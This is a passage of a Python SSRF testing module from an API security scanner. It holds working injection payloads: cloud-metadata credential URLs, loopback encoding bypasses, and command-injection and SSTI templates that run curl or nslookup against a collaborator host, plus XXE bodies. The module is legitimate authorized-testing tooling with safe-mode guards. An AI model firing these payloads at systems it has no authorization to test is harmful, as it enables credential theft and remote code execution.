# SPDX-License-Identifier: Apache-2.0
# Copyright 2024-2026 Moises Tapia
#
# This file is part of APILeaks (https://github.com/MoisesTapia/apileaks),
# an API security testing tool. Licensed under the Apache License, Version
# 2.0; you may not use this file except in compliance with the License. See
# the LICENSE and NOTICE files in the project root for the full terms.

"""
SSRF Testing Module
Implements OWASP API7 - Server Side Request Forgery testing
"""

import asyncio
import statistics
from dataclasses import dataclass

# Imported lazily via TYPE_CHECKING to avoid circular imports; the spec_schema
# attribute is typed as Optional[Any] at runtime.
from typing import TYPE_CHECKING, Any

from core.config import AuthContext, Severity, SSRFConfig
from core.logging import get_logger
from utils.findings import Finding
from utils.http_client import HTTPRequestEngine, Response
from utils.oast import OASTClient, OASTError, OASTInteraction, create_oast_client

from .registry import OWASPModule

if TYPE_CHECKING:
    pass


# Cloud metadata logical targets — probes for these emit SSRF_CLOUD_METADATA
# when a signature match is found (Requirements 6.6, 2.4). Defined once at
# module scope (audit D04) rather than re-declared inside each test method.
CLOUD_METADATA_TARGETS = frozenset({"169.254.169.254", "metadata.google.internal"})


# ---------------------------------------------------------------------------
# Probe dataclasses
# ---------------------------------------------------------------------------


@dataclass
class InternalProbe:
    """Represents a single internal-target SSRF probe payload.

    Attributes:
        payload: The full URL string to inject (e.g. ``http://169.254.169.254/...``).
        logical_target: Canonical address used for deduplication
            (e.g. ``"127.0.0.1"``).
        extra_headers: Provider-specific headers required by the target, such as
            ``{"Metadata-Flavor": "Google"}`` for GCP.
        is_bypass: ``True`` for IP-encoding bypass variants so the emitted
            finding category can be set to ``SSRF_SCHEME_BYPASS`` rather than
            ``SSRF_INTERNAL_ACCESS``.
    """

    payload: str
    logical_target: str
    extra_headers: dict[str, str]
    is_bypass: bool


@dataclass
class SchemeProbe:
    """Represents a dangerous-scheme SSRF probe payload.

    Attributes:
        payload: The full URL string to inject (e.g. ``gopher://127.0.0.1/``).
        scheme: The bare scheme name (e.g. ``"gopher"``).
    """

    payload: str
    scheme: str


# ---------------------------------------------------------------------------
# Module-level probe constants
# ---------------------------------------------------------------------------

# Dangerous URL schemes to test for scheme-bypass SSRF vulnerabilities.
# This extends the legacy ``file://`` / ``ftp://`` pair from SSRFConfig.file_protocols.
SSRF_SCHEMES: list[str] = [
    "file://",
    "ftp://",
    "gopher://",
    "dict://",
    "sftp://",
    "ldap://",
]

# Cloud provider instance-metadata probes. Each entry carries the full metadata
# path *and* any provider-required headers so they are forwarded with the probe.
CLOUD_METADATA_PROBES: list[InternalProbe] = [
    # AWS IMDSv1
    InternalProbe(
        payload="http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        logical_target="169.254.169.254",
        extra_headers={},
        is_bypass=False,
    ),
    # GCP — requires the Metadata-Flavor header
    InternalProbe(
        payload="http://metadata.google.internal/computeMetadata/v1/instance/",
        logical_target="metadata.google.internal",
        extra_headers={"Metadata-Flavor": "Google"},
        is_bypass=False,
    ),
    # Azure — requires the Metadata header
    InternalProbe(
        payload="http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        logical_target="169.254.169.254",
        extra_headers={"Metadata": "true"},
        is_bypass=False,
    ),
    # DigitalOcean
    InternalProbe(
        payload="http://169.254.169.254/metadata/v1",
        logical_target="169.254.169.254",
        extra_headers={},
        is_bypass=False,
    ),
    # Oracle Cloud Infrastructure
    InternalProbe(
        payload="http://169.254.169.254/opc/v1/instance/",
        logical_target="169.254.169.254",
        extra_headers={},
        is_bypass=False,
    ),
]

# IP-encoding bypass probes for ``127.0.0.1``. All resolve to loopback but use
# alternative encodings that naive blocklists may not catch.
BYPASS_PROBES: list[InternalProbe] = [
    InternalProbe("http://2130706433/", "127.0.0.1", {}, True),  # decimal
    InternalProbe("http://0177.0.0.1/", "127.0.0.1", {}, True),  # octal
    InternalProbe("http://0x7f000001/", "127.0.0.1", {}, True),  # hex
    InternalProbe("http://[::1]/", "127.0.0.1", {}, True),  # IPv6 short
    InternalProbe("http://[0:0:0:0:0:ffff:127.0.0.1]/", "127.0.0.1", {}, True),  # IPv6 full
    InternalProbe("http://0.0.0.0/", "127.0.0.1", {}, True),  # zero IP
    InternalProbe("http://user@127.0.0.1/", "127.0.0.1", {}, True),  # credentials prefix
]


# HTTP methods that change server state. In safe mode these are skipped so that
# the module only issues non-state-changing probes (GET/HEAD).
STATE_CHANGING_METHODS = {"POST", "PUT", "PATCH", "DELETE"}

# Methods considered safe to probe with when safe mode is enabled.
SAFE_METHODS = {"GET", "HEAD"}

# Headers commonly used by servers to determine an upstream/forwarded host and
# therefore prone to SSRF when reflected into outbound requests.
SSRF_PRONE_HEADERS = [
    "X-Forwarded-For",
    "Referer",
    "X-Forwarded-Host",
    "X-Forwarded-Proto",
]

# Query parameter names that frequently carry a URL/host the server will fetch.
SSRF_QUERY_PARAMS = ["url", "uri", "target", "dest", "redirect", "host"]

# JSON body field names commonly used to supply a URL/host for server-side fetching.
# These are injected when body_injection is enabled on POST/PUT/PATCH endpoints
# (Requirement 3.1).
JSON_BODY_FIELDS: list[str] = [
    "url",
    "uri",
    "target",
    "webhook",
    "callback",
    "imageUrl",
    "avatarUrl",
    "feedUrl",
    "importUrl",
    "source",
    "endpoint",
    "api",
    "service",
    "host",
    "destination",
]

# ---------------------------------------------------------------------------
# OAST out-of-band injection vectors (XXE, command injection).
#
# These reuse the OAST collaborator + marker correlation that confirms blind
# SSRF: each payload embeds a unique collaborator subdomain, and a later DNS/
# HTTP interaction on that subdomain proves the vulnerability. They are opt-in
# (--oast-xxe / --oast-cmdi) because they send XML bodies / shell metacharacters
# that are more intrusive than plain URL injection.
# ---------------------------------------------------------------------------

# XXE payload builders. Each takes a collaborator URL and returns an XML body
# whose parsing triggers an out-of-band fetch of that URL (external general
# entity, and an external-DTD parameter entity for parsers that only resolve
# those). ``{url}`` is substituted per payload with a unique subdomain.
XXE_PAYLOAD_TEMPLATES: list[str] = [
    # External general entity referenced from the document body.
    '<?xml version="1.0" encoding="UTF-8"?>\n'
    '<!DOCTYPE root [<!ENTITY xxe SYSTEM "{url}">]>\n'
    "<root>&xxe;</root>",
    # External DTD via a parameter entity (resolved during DTD processing).
    '<?xml version="1.0" encoding="UTF-8"?>\n'
    '<!DOCTYPE root [<!ENTITY % ext SYSTEM "{url}"> %ext;]>\n'
    "<root>oast</root>",
]

# Command-injection payload builders. ``{host}`` is a bare collaborator host,
# ``{url}`` is http://<host>. Variants cover common *nix and Windows shells and
# both separator and substitution contexts.
CMDI_PAYLOAD_TEMPLATES: list[str] = [
    ";curl http://{host}/c;",
    "|curl http://{host}/c",
    "$(curl http://{host}/c)",
    "`curl http://{host}/c`",
    "&nslookup {host}&",
    ";nslookup {host};",
]

# Parameter / field names that frequently feed a shell command or hostname.
CMDI_PARAMS: list[str] = [
    "cmd",
    "command",
    "exec",
    "ping",
    "host",
    "ip",
    "domain",
    "name",
    "query",
    "target",
]

# SSTI (Server-Side Template Injection) payloads. These evaluate server-side and,
# on a vulnerable engine, run a shell command that calls out to the collaborator
# — confirming template injection *and* the resulting RCE out-of-band. Because
# the payloads contain literal ``{{ }}`` / ``${ }`` braces, the collaborator host
# is substituted via ``str.replace`` of the ``OAST_HOST`` sentinel (NOT
# ``str.format``, which would choke on the template braces).
_SSTI_HOST_SENTINEL = "OAST_HOST"
SSTI_PAYLOAD_TEMPLATES: list[str] = [
    # Jinja2 (Python) — os via the lipsum global's module globals.
    "{{lipsum.__globals__['os'].popen('curl http://OAST_HOST/s').read()}}",
    # Jinja2 (Python) — cycler global path.
    "{{cycler.__init__.__globals__.os.popen('curl http://OAST_HOST/s').read()}}",
    # Ruby ERB.
    "<%= `curl http://OAST_HOST/s` %>",
    # Apache Freemarker (Java).
    "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex('curl http://OAST_HOST/s')}",
    # Smarty (PHP).
    "{system('curl http://OAST_HOST/s')}",
    # Twig (PHP) — filter/map to system.
    "{{['curl http://OAST_HOST/s']|map('system')|join}}",
]

# Parameter / field names frequently rendered through a template engine.
SSTI_PARAMS: list[str] = [
    "template",
    "name",
    "content",
    "message",
    "subject",
    "title",
    "greeting",
    "input",
    "query",
    "q",
]

# Signatures that indicate cloud metadata or internal-host content was reached.
INTERNAL_TARGET_SIGNATURES = [
    "ami-id",
    "instance-id",
    "instance-action",
    "iam/security-credentials",
    "meta-data",
    "computeMetadata",
    "metadata.google.internal",
    "access_token",
    "security-credentials",
    "local-hostname",
    "public-ipv4",
]

# Signatures that indicate file-system content was returned (e.g. /etc/passwd,
# directory listings) via a file:// or ftp:// payload.
FILE_PROTOCOL_SIGNATURES = [
    "root:x:",
    "root:",
    "daemon:",
    "bin:x:",
    "nobody:",
    "/bin/bash",
    "/usr/sbin/nologin",
    "Index of /",
    "Directory listing for",
]


class SSRFTestingModule(OWASPModule):
    """
    SSRF Testing Module for detecting Server Side Request Forgery (OWASP API7).

    For each endpoint the module injects internal targets (e.g. cloud metadata
    endpoints, loopback hosts) and file-protocol payloads into query parameters
    and SSRF-prone request headers. It emits:
      - SSRF_INTERNAL_ACCESS when internal/metadata content is reachable.
      - FILE_PROTOCOL_ACCESS when file-system content is returned.

    Safe Mode (config.safe_mode) restricts probing to non-state-changing
    methods (GET/HEAD) and skips state-changing methods entirely.
    """

    def __init__(
        self,
        config: SSRFConfig,
        http_client: HTTPRequestEngine,
        auth_contexts: list[AuthContext],
        spec_schema: "Any | None" = None,
    ):
        super().__init__(config)
        self.http_client = http_client
        self.auth_contexts = auth_contexts
        self.logger = get_logger(__name__).bind(module="ssrf")

        # Create auth context mapping
        self.auth_context_map = {ctx.name: ctx for ctx in auth_contexts}

        # Safe mode flag — read directly from the config field (Requirement 1.1, 10.6).
        self.safe_mode = self.config.safe_mode

        # Optional SpecSchema from --openapi / --postman / --swagger sources.
        # When present, _test_body_injection uses the spec to target only the
        # body fields actually declared for each endpoint, rather than injecting
        # all 15 generic JSON_BODY_FIELDS blindly. Falls back to JSON_BODY_FIELDS
        # when spec_schema is None or the endpoint has no declared operation.
        self.spec_schema = spec_schema

        # Deduplication tracker (Requirement 12.5, design §8).
        # Tracks (endpoint_url, category, logical_target) tuples already emitted.
        self._emitted: set[tuple[str, str, str]] = set()
        # Maps the dedup key to the first-emitted Finding so payloads can be
        # appended when a duplicate is detected.
        self._emitted_findings: dict[tuple[str, str, str], Finding] = {}

        # OAST (out-of-band) collaborator for confirmed blind SSRF. Created and
        # registered at the start of execute_tests() when config.oast_enabled,
        # and torn down at the end. None when OAST is disabled or registration
        # failed (in which case the scan continues with the inline heuristic).
        self._oast: OASTClient | None = None
        # Poll schedule after the probing sweep. Exposed as attributes so tests
        # can drive correlation deterministically without real sleeps.
        self._oast_poll_attempts: int = 5
        self._oast_poll_interval: float = 2.0

        self.logger.info(
            "SSRF Testing Module initialized",
            internal_targets=len(config.internal_targets),
            additional_targets=len(config.additional_internal_targets),
            bypass_encodings=config.bypass_encodings,
            safe_mode=self.safe_mode,
            spec_schema=spec_schema is not None,
        )

    def get_module_name(self) -> str:
        """Get module name"""
        return "ssrf"

    async def execute_tests(self, endpoints: list[Any]) -> list[Finding]:
        """
        Execute SSRF tests on discovered endpoints.

        Args:
            endpoints: List of discovered endpoints

        Returns:
            List of SSRF findings. Returns [] (with no HTTP requests) for an
            empty endpoint list.
        """
        # Reset per-scan deduplication state so re-runs are independent
        # (Requirement 12.5, design §8).
        self._emitted = set()
        self._emitted_findings = {}

        # Empty-input safety: no endpoints -> no work, no requests.
        if not endpoints:
            self.logger.info("No endpoints provided for SSRF testing")
            return []

        self.logger.info(
            "Starting SSRF testing", endpoints_count=len(endpoints), safe_mode=self.safe_mode
        )

        findings: list[Finding] = []

        # Use first available auth context for testing
        if self.auth_contexts:
            self.http_client.set_auth_context(self.auth_contexts[0])

        internal_probes, scheme_probes = self._build_probe_set()

        self.logger.debug(
            "Probe set built",
            internal_probes=len(internal_probes),
            scheme_probes=len(scheme_probes),
        )

        # Set up the OAST collaborator before any probing so per-payload
        # subdomains can be minted and injected during _test_oob_injection.
        # Registration failure is non-fatal: the scan falls back to the inline
        # heuristic and any configured callback_url.
        await self._setup_oast()

        for endpoint in endpoints:
            endpoint_url = endpoint.url if hasattr(endpoint, "url") else str(endpoint)
            method = endpoint.method if hasattr(endpoint, "method") else "GET"

            # Honor safe mode: skip state-changing methods entirely and only
            # probe with non-state-changing methods.
            if self.safe_mode:
                if method.upper() in STATE_CHANGING_METHODS:
                    self.logger.debug(
                        "Skipping state-changing endpoint in safe mode",
                        endpoint=endpoint_url,
                        method=method,
                    )
                    continue
                if method.upper() not in SAFE_METHODS:
                    method = "GET"

            try:
                endpoint_findings = await self._test_endpoint(
                    endpoint_url, method, internal_probes, scheme_probes
                )
                findings.extend(endpoint_findings)
            except Exception as e:
                self.logger.debug("SSRF endpoint test failed", endpoint=endpoint_url, error=str(e))

            try:
                port_scan_findings = await self._test_port_scan(endpoint_url, method)
                findings.extend(port_scan_findings)
            except Exception as e:
                self.logger.debug("SSRF port scan test failed", endpoint=endpoint_url, error=str(e))

            try:
                redirect_chain_findings = await self._test_redirect_chain(
                    endpoint_url, method, internal_probes
                )
                findings.extend(redirect_chain_findings)
            except Exception as e:
                self.logger.debug(
                    "SSRF redirect-chain test failed", endpoint=endpoint_url, error=str(e)
                )

        # --- Import sources (Full_Replay_Mode) ---
        # Load Burp XML / HAR requests and probe each one independently.
        has_import_sources = bool(self.config.burp_xml_path or self.config.har_path)
        if has_import_sources:
            try:
                imported_requests = self._load_import_sources()
            except Exception as exc:
                self.logger.error(
                    "Failed to load import sources; skipping Full_Replay_Mode",
                    error=str(exc),
                )
                imported_requests = []

            # Determine the base URL from the first endpoint or fall back to
            # the first endpoint string.
            base_url: str = ""
            if endpoints:
                first = endpoints[0]
                raw = first.url if hasattr(first, "url") else str(first)
                from urllib.parse import urlsplit, urlunsplit

                parts = urlsplit(raw)
                base_url = urlunsplit((parts.scheme, parts.netloc, "", "", ""))

            for imp_req in imported_requests:
                try:
                    imp_findings = await self._test_imported_request(
                        imp_req, base_url, internal_probes, scheme_probes
                    )
                    findings.extend(imp_findings)
                except Exception as exc:
                    self.logger.debug(
                        "Full_Replay_Mode probe failed",
                        method=imp_req.method,
                        path=imp_req.path,
                        error=str(exc),
                    )

        # Poll the OAST collaborator and emit confirmed blind-SSRF findings for
        # any injected subdomain that produced a real out-of-band interaction.
        try:
            findings.extend(await self._correlate_oast())
        except Exception as exc:
            self.logger.debug("OAST correlation failed", error=str(exc))
        finally:
            await self._teardown_oast()

        self.logger.info(
            "SSRF testing completed",
            total_findings=len(findings),
            critical_findings=len([f for f in findings if f.severity == Severity.CRITICAL]),
        )

        return findings

    # ------------------------------------------------------------------ OAST
    async def _setup_oast(self) -> None:
        """Register an OAST collaborator session when ``oast_enabled``.

        Non-fatal on failure: logs a warning, leaves ``self._oast`` as ``None``
        so the rest of the scan proceeds with the inline heuristic.
        """
        self._oast = None
        if not getattr(self.config, "oast_enabled", False):
            return
        try:
            client = create_oast_client(
                getattr(self.config, "oast_server", None),
                token=getattr(self.config, "oast_token", None),
            )
            await client.register()
        except OASTError as exc:
            self.logger.warning(
                "OAST collaborator unavailable; continuing without out-of-band confirmation",
                error=str(exc),
            )
            return
        self._oast = client
        vectors = ["ssrf"]
        if getattr(self.config, "oast_xxe", False):
            vectors.append("xxe")
        if getattr(self.config, "oast_cmdi", False):
            vectors.append("cmdi")
        if getattr(self.config, "oast_ssti", False):
            vectors.append("ssti")
        self.logger.info(
            "OAST enabled for out-of-band confirmation",
            server=client.server,
            vectors=",".join(vectors),
        )

    async def _teardown_oast(self) -> None:
        """Deregister and close the OAST collaborator, if any."""
        if self._oast is None:
            return
        try:
            await self._oast.deregister()
        finally:
            await self._oast.close()
            self._oast = None

    async def _correlate_oast(self) -> "list[Finding]":
        """Poll the collaborator and emit confirmed blind-SSRF findings.

        Polls up to ``self._oast_poll_attempts`` times, sleeping
        ``self._oast_poll_interval`` seconds between attempts (out-of-band DNS
        and HTTP callbacks can arrive a few seconds after the probe). Each
        injected subdomain that receives an interaction yields a single
        ``SSRF_BLIND_CONFIRMED`` (CRITICAL) finding; multiple protocols for the
        same subdomain are aggregated into that one finding.
        """
        if self._oast is None:
            return []

        # unique subdomain id -> (tag, set of observed protocols, first interaction)
        hits: dict[str, tuple[dict[str, Any], set[str], OASTInteraction]] = {}
        for attempt in range(max(1, self._oast_poll_attempts)):
            if attempt > 0 and self._oast_poll_interval > 0:
                await asyncio.sleep(self._oast_poll_interval)
            try:
                interactions = await self._oast.poll()
            except OASTError as exc:
                self.logger.debug("OAST poll failed", attempt=attempt, error=str(exc))
                continue
            for interaction in interactions:
                if interaction.tag is None:
                    # An interaction we cannot correlate (e.g. noise); skip it.
                    continue
                key = interaction.unique_id
                if key in hits:
                    hits[key][1].add(interaction.protocol)
                else:
                    hits[key] = (interaction.tag, {interaction.protocol}, interaction)

        findings: list[Finding] = []
        for unique_id, (tag, protocols, interaction) in hits.items():
            finding = self._make_oast_finding(tag, protocols, interaction)
            deduped = self._dedup_finding(finding, unique_id)
            if deduped is not None:
                findings.append(deduped)

        if findings:
            self.logger.warning(
                "Confirmed out-of-band vulnerabilities via OAST interactions",
                confirmed=len(findings),
            )
        return findings

    # Per-vector finding metadata: category, OWASP id, and the human phrase
    # describing what the out-of-band interaction proves.
    _OAST_VECTOR_META: dict[str, tuple[str, str, str, str]] = {
        "ssrf": (
            "SSRF_BLIND_CONFIRMED",
            "API7",
            "blind SSRF",
            "Validate and allow-list all outbound request destinations, block "
            "access to internal/link-local ranges and cloud metadata endpoints, "
            "and disable unused URL-fetch features.",
        ),
        "xxe": (
            "XXE_OOB_CONFIRMED",
            "API8",
            "out-of-band XXE (external XML entity)",
            "Disable external entity and DTD processing in the XML parser "
            "(resolve_entities=False / FEATURE_SECURE_PROCESSING), and reject "
            "DOCTYPE declarations on untrusted input.",
        ),
        "cmdi": (
            "CMDI_OOB_CONFIRMED",
            "API8",
            "out-of-band OS command injection",
            "Never pass user input to a shell. Use parameterized process APIs "
            "without a shell, strict allow-list validation, and drop shell "
            "metacharacters.",
        ),
        "ssti": (
            "SSTI_OOB_CONFIRMED",
            "API8",
            "out-of-band SSTI (server-side template injection) with RCE",
            "Never render user input as a template. Use a logic-less/sandboxed "
            "engine, pass user data only as bound variables, and never "
            "concatenate input into template source.",
        ),
    }

    def _make_oast_finding(
        self,
        tag: dict[str, Any],
        protocols: "set[str]",
        interaction: OASTInteraction,
    ) -> Finding:
        """Build a confirmed out-of-band finding from a correlated interaction.

        The finding category/severity is selected by the payload's ``vector``
        tag (blind SSRF, OOB XXE, or OOB command injection).
        """
        endpoint_url = str(tag.get("endpoint", ""))
        method = str(tag.get("method", "GET"))
        vector = str(tag.get("vector", "ssrf"))
        injection_type = str(tag.get("injection_type", "unknown"))
        param = str(tag.get("param", ""))
        proto_list = ", ".join(sorted(p for p in protocols if p)) or "dns"
        remote = interaction.remote_address or "unknown"

        category, owasp_category, phrase, recommendation = self._OAST_VECTOR_META.get(
            vector, self._OAST_VECTOR_META["ssrf"]
        )
        # Full_Replay_Mode hits carry the original Burp/HAR auth/session headers,
        # so call that out explicitly — it is what makes the confirmation hold on
        # a real authenticated engagement.
        replay_note = (
            " (replayed Burp/HAR request with the original auth/session headers)"
            if str(tag.get("source", "")) == "replay"
            else ""
        )
        evidence = (
            f"Confirmed {phrase} via {injection_type} injection into "
            f"'{param}'{replay_note}. The server initiated an out-of-band "
            f"{proto_list} interaction to the unique collaborator subdomain "
            f"'{interaction.unique_id}' (source {remote}). This proves the "
            f"payload executed out-of-band on the target."
        )
        # Surface the collaborator's own record of the interaction so the finding
        # is directly citable in a report (timestamp + captured request).
        if interaction.timestamp:
            evidence += f" First interaction at {interaction.timestamp}."
        if interaction.raw_request:
            captured = " ".join(interaction.raw_request.split())
            evidence += f" Captured request: {captured[:180]}"

        return self._new_finding(
            id="",
            category=category,
            owasp_category=owasp_category,
            severity=Severity.CRITICAL,
            endpoint=endpoint_url,
            method=method,
            status_code=0,
            response_size=0,
            response_time=0.0,
            evidence=evidence,
            recommendation=recommendation,
            payload=f"{vector}:{injection_type}[{param}] -> {interaction.unique_id}.<oast>",
        )

    def _mint_oast_host(
        self, endpoint_url: str, method: str, vector: str, injection_type: str, param: str
    ) -> str:
        """Mint a unique collaborator subdomain tagged with its injection context."""
        assert self._oast is not None
        return self._oast.new_payload(
            {
                "endpoint": endpoint_url,
                "method": method,
                "vector": vector,
                "injection_type": injection_type,
                "param": param,
            }
        )

    async def _inject_oast_payloads(self, endpoint_url: str, method: str) -> None:
        """Inject unique OAST subdomains for every enabled out-of-band vector.

        No findings are produced here — out-of-band hits are collected later by
        :meth:`_correlate_oast`. Each injection point gets its own unique
        subdomain so a later interaction pinpoints exactly which payload fired.

        Always runs the blind-SSRF vector; XXE and command-injection vectors are
        opt-in via ``config.oast_xxe`` / ``config.oast_cmdi``.
        """
        if self._oast is None:
            return
        await self._inject_oast_ssrf(endpoint_url, method)
        if getattr(self.config, "oast_xxe", False):
            await self._inject_oast_xxe(endpoint_url, method)
        if getattr(self.config, "oast_cmdi", False):
            await self._inject_oast_cmdi(endpoint_url, method)
        if getattr(self.config, "oast_ssti", False):
            await self._inject_oast_ssti(endpoint_url, method)

    async def _inject_oast_ssrf(self, endpoint_url: str, method: str) -> None:
        """Inject plain collaborator URLs into every SSRF injection point."""

        async def _inject(injection_type: str, param: str) -> None:
            host = self._mint_oast_host(endpoint_url, method, "ssrf", injection_type, param)
            url = f"http://{host}"
            if injection_type == "query":
                await self._probe(endpoint_url, method, params={param: url})
            elif injection_type == "header":
                await self._probe(endpoint_url, method, headers={param: url})
            elif injection_type == "body":
                await self._probe(
                    endpoint_url,
                    method,
                    headers={"Content-Type": "application/json"},
                    json={param: url},
                )

        for param in SSRF_QUERY_PARAMS:
            await _inject("query", param)
        for header in SSRF_PRONE_HEADERS:
            await _inject("header", header)
        if method.upper() in {"POST", "PUT", "PATCH"} and not self.config.safe_mode:
            # Built-in body fields plus any operator-supplied --ssrf-body-field
            # names (deduplicated, order preserved) so blind endpoints whose
            # field is non-standard (e.g. callback_url, page_url) are reachable.
            body_fields = list(JSON_BODY_FIELDS)
            for extra in getattr(self.config, "extra_body_fields", []) or []:
                if extra not in body_fields:
                    body_fields.append(extra)
            for field_name in body_fields:
                await _inject("body", field_name)

    async def _inject_oast_xxe(self, endpoint_url: str, method: str) -> None:
        """Send XML bodies whose external entities fetch a collaborator URL.

        Each XXE payload variant uses its own unique subdomain so a later
        interaction identifies which variant the target's XML parser resolved.
        State-changing methods are skipped in safe mode.
        """
        probe_method = method.upper() if method.upper() in {"POST", "PUT", "PATCH"} else "POST"
        if self.safe_mode and probe_method in STATE_CHANGING_METHODS:
            return
        for idx, template in enumerate(XXE_PAYLOAD_TEMPLATES):
            host = self._mint_oast_host(
                endpoint_url, probe_method, "xxe", "xml-body", f"variant{idx}"
            )
            body = template.format(url=f"http://{host}/xxe")
            await self._probe_raw(
                endpoint_url,
                probe_method,
                data=body,
                headers={"Content-Type": "application/xml"},
            )

    async def _inject_oast_cmdi(self, endpoint_url: str, method: str) -> None:
        """Inject command-injection payloads that call out to a collaborator.

        Payloads go into query params, a User-Agent header, and JSON body fields
        (on body-carrying methods). Each (param, variant) pair gets a unique
        subdomain so a later DNS/HTTP hit pinpoints the exact injection point.
        """

        async def _inject(injection_type: str, param: str) -> None:
            for vidx, template in enumerate(CMDI_PAYLOAD_TEMPLATES):
                host = self._mint_oast_host(
                    endpoint_url, method, "cmdi", injection_type, f"{param}#{vidx}"
                )
                payload = template.format(host=host, url=f"http://{host}")
                if injection_type == "query":
                    await self._probe(endpoint_url, method, params={param: payload})
                elif injection_type == "header":
                    await self._probe(endpoint_url, method, headers={"User-Agent": payload})
                elif injection_type == "body":
                    await self._probe(
                        endpoint_url,
                        method,
                        headers={"Content-Type": "application/json"},
                        json={param: payload},
                    )

        for param in CMDI_PARAMS:
            await _inject("query", param)
        await _inject("header", "User-Agent")
        if method.upper() in {"POST", "PUT", "PATCH"} and not self.safe_mode:
            for param in CMDI_PARAMS:
                await _inject("body", param)

    async def _inject_oast_ssti(self, endpoint_url: str, method: str) -> None:
        """Inject server-side template-injection payloads that RCE out-of-band.

        Covers the common engines (Jinja2, ERB, Freemarker, Smarty, Twig). Each
        (param, engine-variant) pair gets a unique subdomain so a later DNS/HTTP
        hit pinpoints the exact injection point and the engine that evaluated it.
        """

        async def _inject(injection_type: str, param: str) -> None:
            for vidx, template in enumerate(SSTI_PAYLOAD_TEMPLATES):
                host = self._mint_oast_host(
                    endpoint_url, method, "ssti", injection_type, f"{param}#{vidx}"
                )
                payload = template.replace(_SSTI_HOST_SENTINEL, host)
                if injection_type == "query":
                    await self._probe(endpoint_url, method, params={param: payload})
                elif injection_type == "body":
                    await self._probe(
                        endpoint_url,
                        method,
                        headers={"Content-Type": "application/json"},
                        json={param: payload},
                    )

        for param in SSTI_PARAMS:
            await _inject("query", param)
        if method.upper() in {"POST", "PUT", "PATCH"} and not self.safe_mode:
            for param in SSTI_PARAMS:
                await _inject("body", param)

    async def _inject_oast_imported(
        self,
        probe_url: str,
        method: str,
        imported_req: "Any",
        body_fields: list[str],
        base_headers: dict[str, str],
    ) -> None:
        """Inject unique OAST subdomains into a replayed Burp/HAR request.

        This is the out-of-band counterpart to the in-band Full_Replay_Mode
        probing: for each URL-like body field it mints a unique collaborator
        subdomain and replays the original request with that field set to the
        collaborator URL, **preserving the imported request's own auth/session
        headers** (``base_headers``). A later out-of-band interaction therefore
        confirms blind SSRF in the real, authenticated engagement context.

        No findings are produced here — :meth:`_correlate_oast` (run once after
        all endpoints and import sources) collects and correlates the hits.
        """
        if self._oast is None or imported_req.body is None:
            return
        for field_name in body_fields:
            host = self._oast.new_payload(
                {
                    "endpoint": probe_url,
                    "method": method,
                    "vector": "ssrf",
                    "injection_type": "body",
                    "param": field_name,
                    "source": "replay",
                }
            )
            body = dict(imported_req.body)
            body[field_name] = f"http://{host}"
            await self._probe(probe_url, method, headers=base_headers, json=body)

    async def _test_endpoint(
        self,
        endpoint_url: str,
        method: str,
        internal_probes: list[InternalProbe],
        scheme_probes: list[SchemeProbe],
    ) -> list[Finding]:
        """
        Test a single endpoint by injecting internal probes and scheme probes
        into query parameters and SSRF-prone headers, then delegating to body
        and OOB injection.

        Category selection rules (Requirements 2.1–2.8, 5.4, 6.6):
        - InternalProbe with ``is_bypass=True`` and (signature match OR 2xx):
          emit ``SSRF_SCHEME_BYPASS`` (HIGH).
        - InternalProbe with ``logical_target`` in cloud-metadata set and
          signature match: emit ``SSRF_CLOUD_METADATA`` (CRITICAL).
        - Any other InternalProbe signature/success match:
          emit ``SSRF_INTERNAL_ACCESS`` (CRITICAL).
        - SchemeProbe with status < 500: emit ``SSRF_SCHEME_BYPASS`` (HIGH).
        - SchemeProbe with file-system signature match: emit
          ``FILE_PROTOCOL_ACCESS`` (CRITICAL).
        All findings are routed through ``_dedup_finding()`` before appending.
        """
        findings: list[Finding] = []

        # 1. Internal-target injection (query params + headers)
        for probe in internal_probes:
            payload = probe.payload

            for injection_type, probe_kwargs in (
                ("query", {"params": dict.fromkeys(SSRF_QUERY_PARAMS, payload)}),
                ("header", {"headers": self._build_probe_headers(probe, payload)}),
            ):
                result = await self._probe(endpoint_url, method, **probe_kwargs)
                # Get the raw finding from the base analyzer (always SSRF_INTERNAL_ACCESS).
                raw_finding = self._analyze_internal_response(
                    endpoint_url, method, payload, result, injection_type
                )
                if raw_finding is None:
                    continue

                # Determine the response status for bypass detection.
                status_code = result.status_code if result is not None else 0
                is_2xx = 200 <= status_code < 300

                # Signature was matched if _analyze_internal_response returned a finding.
                signature_matched = (
                    self._match_signature(
                        self._response_text(result) if result else "",
                        INTERNAL_TARGET_SIGNATURES,
                    )
                    is not None
                )

                # --- Category/severity override ---
                if probe.is_bypass and (signature_matched or is_2xx):
                    # Bypass-encoded loopback that produced a hit → SSRF_SCHEME_BYPASS (HIGH)
                    raw_finding.category = "SSRF_SCHEME_BYPASS"
                    raw_finding.severity = Severity.HIGH
                    raw_finding.recommendation = (
                        "Blocklist-based SSRF filters can be evaded with IP-encoding "
                        "bypass variants (decimal, octal, hex, IPv6). Use an explicit "
                        "allow-list of permitted outbound targets instead of a deny-list."
                    )
                elif probe.logical_target in CLOUD_METADATA_TARGETS and signature_matched:
                    # Cloud metadata endpoint that returned recognisable content → SSRF_CLOUD_METADATA (CRITICAL)
                    raw_finding.category = "SSRF_CLOUD_METADATA"
                    raw_finding.severity = Severity.CRITICAL
                    raw_finding.recommendation = (
                        "Cloud instance metadata endpoints are reachable via SSRF. "
                        "Block outbound access to 169.254.169.254 and metadata.google.internal "
                        "at the network layer, and use IMDSv2 (token-required) on AWS instances."
                    )
                # else: keep SSRF_INTERNAL_ACCESS / CRITICAL from _analyze_internal_response

                deduped = self._dedup_finding(raw_finding, probe.logical_target)
                if deduped is not None:
                    findings.append(deduped)

        # 2. Scheme-probe injection (query params + headers)
        for scheme_probe in scheme_probes:
            payload = scheme_probe.payload

            for injection_type, probe_kwargs in (
                ("query", {"params": dict.fromkeys(SSRF_QUERY_PARAMS, payload)}),
                ("header", {"headers": dict.fromkeys(SSRF_PRONE_HEADERS, payload)}),
            ):
                result = await self._probe(endpoint_url, method, **probe_kwargs)

                # Check for file-system signatures first.
                file_finding = self._analyze_file_response(
                    endpoint_url, method, payload, result, injection_type
                )

                if file_finding is not None:
                    # FILE_PROTOCOL_ACCESS (CRITICAL) — file-system content matched.
                    deduped = self._dedup_finding(file_finding, scheme_probe.scheme)
                    if deduped is not None:
                        findings.append(deduped)
                elif result is not None and result.status_code < 500:
